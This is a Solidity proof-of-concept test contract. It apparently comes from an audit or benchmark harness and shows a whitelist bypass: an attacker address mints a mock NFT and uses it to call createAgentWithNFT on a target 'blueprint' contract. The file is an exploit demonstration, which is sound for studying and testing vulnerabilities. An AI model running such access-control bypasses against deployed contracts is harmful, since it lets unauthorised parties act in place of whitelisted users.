// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 tokenId = 1;
        nft.mint(attacker, tokenId);

        bytes32 pid = keccak256("whitelist-bypass-project");
        string memory proposal = "base64proposal";
        string memory url = "https://example.com";

        vm.prank(attacker);
        bytes32 reqId = blueprint.createAgentWithNFT(pid, proposal, address(0), url, tokenId);

        assertTrue(reqId != bytes32(0), "non-whitelisted NFT holder failed to create agent");
    }
}
